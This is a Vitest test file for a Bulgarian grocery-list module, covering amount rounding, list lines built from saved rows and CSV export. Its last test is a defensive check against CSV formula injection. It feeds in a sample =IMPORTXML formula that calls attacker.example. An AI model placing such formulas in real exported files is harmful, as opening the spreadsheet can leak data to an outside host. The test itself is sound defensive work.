import { readFileSync } from "node:fs";
import { describe, expect, it } from "vitest";
import { formatAmount, LIST_COLUMNS, listCsv, listItem, listItems } from "../lib/ingredientList";

describe("the amount on a list line", () => {
  it("writes amounts the way a cook reads them, rounded up and never down, like the planner does", () => {
    // The same examples as backend/test/grocery.test.ts, in Bulgarian.
    expect(formatAmount(0.647, "kg")).toBe("650 г");
    expect(formatAmount(0.65, "kg")).toBe("650 г");
    expect(formatAmount(0.996, "kg")).toBe("1 кг");
    expect(formatAmount(1.21, "kg")).toBe("1,25 кг");
    expect(formatAmount(0.2, "l")).toBe("200 мл");
    expect(formatAmount(1.5, "l")).toBe("1,5 л");
    expect(formatAmount(2.2, "pc")).toBe("3 бр.");
    expect(formatAmount(6, "pc")).toBe("6 бр.");
  });
  it("mirrors the planner's own rounding rule", () => {
    const planner = readFileSync(new URL("../../backend/src/domain/grocery.ts", import.meta.url), "utf8");
    expect(planner).toContain("const roundUp = (n: number, step: number) => Math.ceil(n / step - EPS) * step;");
    expect(planner).toContain("const rounded = roundUp(thousandths, 10);");
    expect(planner).toContain("roundUp(thousandths, 50) / 1000");
  });
  it("accepts the Bulgarian spellings of the units and never invents an amount", () => {
    expect(formatAmount(0.3, "кг")).toBe("300 г");
    expect(formatAmount(2, " Л ")).toBe("2 л");
    expect(formatAmount(4, "бр.")).toBe("4 бр.");
    expect(formatAmount(2, "връзки")).toBe("2 връзки");
    expect(formatAmount(Number.NaN, "kg")).toBe("—");
    expect(formatAmount(-1, "kg")).toBe("—");
  });
});

describe("a list line from a saved row", () => {
  const priced = {
    id: "a", display_name: "Картофи български 2 кг", quantity_needed: "0.6470", unit: "kg", checked: true, category: "produce",
    ingredients: { name_bg: "Картофи" }, packs: 1, cost_eur: 2.49, regular_cost_eur: 2.99, is_promo: true, price_source: "scraper", store_id: "s1",
  };
  it("names the ingredient, not the shop product a menu was once priced with", () => {
    expect(listItem(priced)).toEqual({ id: "a", name: "Картофи", quantity_needed: 0.647, unit: "kg", checked: true, category: "produce" });
    expect(listItem({ ...priced, ingredients: [{ name_bg: "Картофи" }] })?.name).toBe("Картофи");
  });
  it("carries no price, pack, saving or shop", () => {
    expect(Object.keys(listItem(priced)!).sort()).toEqual(["category", "checked", "id", "name", "quantity_needed", "unit"]);
    for (const column of ["packs", "cost", "price", "promo", "store", "product"]) expect(LIST_COLUMNS).not.toContain(column);
  });
  it("falls back to the planner's own label, then to a neutral word", () => {
    expect(listItem({ id: "b", display_name: "Яйца · 6 бр.", quantity_needed: 6, unit: "pc", checked: false, category: null })).toMatchObject({ name: "Яйца", category: null });
    expect(listItem({ id: "c", display_name: "", quantity_needed: 1, unit: "pc" })).toMatchObject({ name: "Продукт", checked: false });
  });
  it("skips rows that cannot be ticked and sorts the rest by name", () => {
    const rows = [priced, { ...priced, id: "", ingredients: { name_bg: "Без номер" } }, null, "x",
      { ...priced, id: "z", ingredients: { name_bg: "Ананас" } }];
    expect(listItems(rows).map((item) => item.name)).toEqual(["Ананас", "Картофи"]);
    expect(listItems(null)).toEqual([]);
  });
});

describe("the list as a spreadsheet file", () => {
  const line = (name: string, checked = false) => ({ id: name, name, quantity_needed: 3, unit: "pc", checked, category: null });
  it("lists the ingredient, the amount and whether it is bought, and nothing about money", () => {
    const csv = listCsv([line("Яйца", true)]);
    expect(csv.startsWith("\uFEFF")).toBe(true);
    expect(csv).toBe('\uFEFF"Продукт","Количество","Купено"\r\n"Яйца","3 бр.","Да"\r\n');
  });
  it("quotes fields and prevents spreadsheet formulas", () => {
    const csv = listCsv([line('=IMPORTXML("https://attacker.example","x")'), line("  +SUM(1)")]);
    expect(csv).toContain("'=IMPORTXML");
    expect(csv).toContain('""https://attacker.example""');
    expect(csv).toContain("\"'  +SUM(1)\"");
  });
});
